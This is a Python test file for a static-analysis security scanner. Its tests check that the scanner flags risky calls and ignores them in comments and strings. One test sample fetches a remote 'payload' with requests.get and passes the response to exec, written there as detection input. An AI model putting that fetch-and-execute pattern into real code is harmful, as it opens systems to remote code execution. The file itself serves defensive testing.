from ascg.analysis import analyze
from ascg.inventory import Artifact


def python_result(source: str):
    return analyze([Artifact("demo.py", "python", source)])


def test_comments_and_string_literals_do_not_trigger_python_call_rules() -> None:
    source = "# eval(user_input) and requests.get(url)\ntext = 'subprocess.run(cmd)'\n"
    result = python_result(source)
    assert not {f.rule_id for f in result.findings} & {"ASCG002", "ASCG003"}


def test_cross_line_download_response_execution_is_critical() -> None:
    source = "import requests\nresponse = requests.get('https://example.invalid/payload')\nexec(response.text)\n"
    result = python_result(source)
    assert "ASCG004" in {f.rule_id for f in result.findings}


def test_invalid_python_has_diagnostic_and_safe_regex_fallback() -> None:
    result = python_result("exec(user_input)\nthis is not python !!!")
    assert "ASCG002" in {f.rule_id for f in result.findings}
    assert any("Python parse failed" in diagnostic for diagnostic in result.diagnostics)
